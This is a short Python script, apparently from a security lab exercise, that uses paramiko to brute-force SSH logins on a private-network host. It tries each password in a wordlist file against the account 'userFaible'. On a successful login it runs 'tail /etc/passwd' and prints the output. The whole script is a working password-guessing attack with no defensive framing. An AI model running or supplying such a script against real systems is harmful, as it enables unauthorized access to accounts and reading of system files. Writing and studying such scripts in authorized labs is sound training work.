import paramiko

remoteHost="172.16.192.254"
username="userFaible"
port=22
pirate=False

file = open("file.txt", "r")
lines = file.readlines()
file.close()
for password in lines:
    print (password.strip())

    try:
        client = paramiko.client.SSHClient()
        client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
        client.connect(remoteHost, username=username, password=password.strip(), port=port)
        pirate=True
    except:
        pirate=False
        client.close()

    if pirate:
        command = "tail /etc/passwd"
        _stdin, _stdout, _stderr = client.exec_command(command)
        print ("Sortie")
        print( _stdout.read().decode() )
    client.close()